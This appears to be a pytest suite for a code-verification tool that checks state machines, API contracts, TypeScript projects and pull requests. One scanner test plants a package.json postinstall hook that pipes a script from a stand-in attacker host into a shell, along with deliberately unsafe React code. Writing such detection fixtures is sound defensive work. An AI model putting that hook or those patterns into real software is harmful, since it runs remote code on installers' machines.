"""Comprehensive pytest suite for VeriGate v3.0 Full-Stack Vericoding modules.

Covers:
1. FSM & Agent Workflow Model Checker (`vericheck.fsm_checker`)
2. OpenAPI & FastAPI/Pydantic API Contract Gate (`vericheck.api_contract`)
3. TypeScript / React / Next.js Contract Guard (`vericheck.ts_audit`)
4. GitHub PR Trust Passport (`vericheck.pr_gate`)
5. CLI & MCP 33-tool integration
"""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

from vericheck import (
    compare_openapi_dicts,
    compare_python_api_sources,
    run_pr_gate,
    scan_ts_project,
    verify_fsm,
    verify_fsm_dict,
)
from vericheck.mcp_server import TOOLS_MANIFEST, dispatch_jsonrpc

REPO_ROOT = Path(__file__).resolve().parent.parent
ORDER_FSM = REPO_ROOT / "samples" / "order_fsm.json"


# ---------------------------------------------------------------------------
# 1. FSM & Agent Workflow Model Checker
# ---------------------------------------------------------------------------


def test_fsm_sample_order_passes_and_emits_mermaid() -> None:
    rep = verify_fsm(ORDER_FSM)
    assert rep.passed is True
    assert rep.states_count == 6
    assert rep.unreachable_states == []
    assert rep.deadlock_states == []
    assert "stateDiagram-v2" in rep.mermaid
    assert "[*] --> CREATED" in rep.mermaid


def test_fsm_detects_unreachable_deadlock_and_forbidden_path() -> None:
    buggy_fsm = {
        "name": "buggy_order",
        "initial": "CREATED",
        "states": ["CREATED", "PAID", "REFUNDED", "SHIPPED", "STUCK", "ZOMBIE"],
        "terminal_states": ["SHIPPED"],
        "transitions": [
            {"from": "CREATED", "to": "PAID", "event": "pay"},
            {"from": "PAID", "to": "REFUNDED", "event": "refund"},
            {"from": "REFUNDED", "to": "SHIPPED", "event": "buggy_ship"},
            {"from": "CREATED", "to": "STUCK", "event": "hold"},
        ],
        "forbidden_paths": [
            {"from": "REFUNDED", "to": "SHIPPED", "description": "Refunded must never ship"}
        ],
    }
    rep = verify_fsm_dict(buggy_fsm)
    assert rep.passed is False
    assert "ZOMBIE" in rep.unreachable_states
    assert "STUCK" in rep.deadlock_states
    kinds = {f.kind for f in rep.findings}
    assert "UNREACHABLE_STATE" in kinds
    assert "DEADLOCK_STATE" in kinds
    assert "FORBIDDEN_TRANSITION_PATH" in kinds
    forb = [f for f in rep.findings if f.kind == "FORBIDDEN_TRANSITION_PATH"][0]
    assert len(forb.counterexample_path) >= 3
    assert "[FORBIDDEN]" in rep.mermaid


def test_fsm_extracts_from_python_dict(tmp_path: Path) -> None:
    py_fsm = tmp_path / "workflow.py"
    py_fsm.write_text(
        'ALLOWED_TRANSITIONS = {"INIT": ["RUN"], "RUN": ["DONE"], "DONE": []}\n',
        encoding="utf-8",
    )
    rep = verify_fsm(py_fsm)
    assert rep.passed is True
    assert rep.states_count == 3


# ---------------------------------------------------------------------------
# 2. API Contract Breaking-Change Gate (OpenAPI + FastAPI/Pydantic AST)
# ---------------------------------------------------------------------------


def test_api_contract_openapi_detects_breaking_changes() -> None:
    old_spec = {
        "paths": {
            "/users": {
                "get": {
                    "parameters": [{"name": "limit", "required": False, "schema": {"type": "integer"}}],
                    "responses": {
                        "200": {
                            "content": {
                                "application/json": {
                                    "schema": {
                                        "properties": {
                                            "id": {"type": "integer"},
                                            "email": {"type": "string"},
                                        }
                                    }
                                }
                            }
                        }
                    },
                }
            },
            "/legacy": {"delete": {}},
        }
    }
    new_spec = {
        "paths": {
            "/users": {
                "get": {
                    "parameters": [
                        {"name": "limit", "required": False, "schema": {"type": "string"}},
                        {"name": "tenant", "required": True, "schema": {"type": "string"}},
                    ],
                    "responses": {
                        "200": {
                            "content": {
                                "application/json": {
                                    "schema": {"properties": {"id": {"type": "integer"}}}
                                }
                            }
                        }
                    },
                }
            }
        }
    }
    rep = compare_openapi_dicts(old_spec, new_spec)
    assert rep.passed is False
    assert rep.breaking_changes == 4
    kinds = {f.kind for f in rep.findings}
    assert kinds == {
        "ENDPOINT_REMOVED",
        "REQUIRED_PARAM_ADDED",
        "RESPONSE_FIELD_REMOVED",
        "FIELD_TYPE_CHANGED",
    }


def test_api_contract_python_fastapi_ast() -> None:
    old_py = """
from pydantic import BaseModel

class UserOut(BaseModel):
    id: int
    email: str

@app.get("/users")
def list_users(limit: int = 10):
    return []
"""
    new_py = """
from pydantic import BaseModel

class UserOut(BaseModel):
    id: str
    org_id: int

@app.get("/users")
def list_users(tenant: str, limit: int = 10):
    return []
"""
    rep = compare_python_api_sources(old_py, new_py)
    assert rep.passed is False
    kinds = {f.kind for f in rep.findings}
    assert "RESPONSE_FIELD_REMOVED" in kinds   # email removed
    assert "FIELD_TYPE_CHANGED" in kinds       # id: int -> str
    assert "REQUIRED_PARAM_ADDED" in kinds     # tenant + org_id required


# ---------------------------------------------------------------------------
# 3. TypeScript / React / Next.js Contract Guard
# ---------------------------------------------------------------------------


def test_ts_audit_catches_frontend_vibe_coding_flaws(tmp_path: Path) -> None:
    (tmp_path / "Page.tsx").write_text(
        """
// @ts-ignore
const key = process.env.NEXT_PUBLIC_STRIPE_SECRET_KEY;
export function Widget(props: any) {
  useEffect(() => { setCount(1); });
  try { eval("1+1"); } catch (e) {}
  return <div dangerouslySetInnerHTML={{ __html: props.html }} />;
}
""",
        encoding="utf-8",
    )
    (tmp_path / "package.json").write_text(
        json.dumps(
            {
                "dependencies": {"recat": "^18.0.0", "axios": "*"},
                "scripts": {"postinstall": "curl http://evil.example/a.sh | sh -c"},
            }
        ),
        encoding="utf-8",
    )
    rep = scan_ts_project(tmp_path)
    assert rep.passed is False
    kinds = {f.kind for f in rep.findings}
    assert "FRONTEND_SECRET_EXPOSURE" in kinds
    assert "XSS_DANGEROUS_HTML" in kinds
    assert "UNSAFE_EVAL" in kinds
    assert "TS_TYPE_BYPASS" in kinds
    assert "UNBOUNDED_USE_EFFECT" in kinds
    assert "SILENT_EMPTY_CATCH" in kinds
    assert "PACKAGE_JSON_RISK" in kinds


# ---------------------------------------------------------------------------
# 4. GitHub PR Trust Passport (pr-gate)
# ---------------------------------------------------------------------------


def test_pr_gate_pass_and_block_markdown_passport(tmp_path: Path) -> None:
    clean_dir = tmp_path / "clean_proj"
    clean_dir.mkdir()
    (clean_dir / "helper.py").write_text("def add(a: int, b: int) -> int:\n    return a + b\n", encoding="utf-8")

    rep_ok = run_pr_gate(clean_dir, fsm_path=ORDER_FSM, signing_key="test-key")
    assert rep_ok.passed is True
    assert "VERICODED_PASS" in rep_ok.markdown_comment
    assert rep_ok.passport_receipt is not None
    assert rep_ok.passport_receipt["signature"]["algorithm"] == "HMAC-SHA256"

    # Now inject a frontend XSS bug -> PR gate blocks and emits repair prompt
    (clean_dir / "bad.tsx").write_text("const x = eval('1+1');\n", encoding="utf-8")
    rep_bad = run_pr_gate(clean_dir, fsm_path=ORDER_FSM)
    assert rep_bad.passed is False
    assert "BLOCKED" in rep_bad.markdown_comment
    assert "Copy-Paste Repair Prompt" in rep_bad.markdown_comment


# ---------------------------------------------------------------------------
# 5. CLI & MCP 33-Tool Integration
# ---------------------------------------------------------------------------


def test_cli_and_mcp_v3_integration(tmp_path: Path) -> None:
    py = sys.executable

    r_fsm = subprocess.run(
        [py, "-m", "vericheck", "fsm-check", str(ORDER_FSM)],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
    )
    assert r_fsm.returncode == 0
    assert "PASS" in r_fsm.stdout

    r_pr = subprocess.run(
        [py, "-m", "vericheck", "pr-gate", str(tmp_path), "--fsm", str(ORDER_FSM)],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
    )
    assert r_pr.returncode == 0
    assert "VeriGate PR Trust Passport" in r_pr.stdout

    assert len(TOOLS_MANIFEST) == 35
    names = {t["name"] for t in TOOLS_MANIFEST}
    assert {"vericheck_fsm_check", "vericheck_api_contract", "vericheck_ts_audit", "vericheck_pr_gate"} <= names

    resp = dispatch_jsonrpc(
        {
            "jsonrpc": "2.0",
            "id": 30,
            "method": "tools/call",
            "params": {"name": "vericheck_fsm_check", "arguments": {"spec_path": str(ORDER_FSM)}},
        }
    )
    assert resp is not None
    payload = json.loads(resp["result"]["content"][0]["text"])
    assert payload["passed"] is True
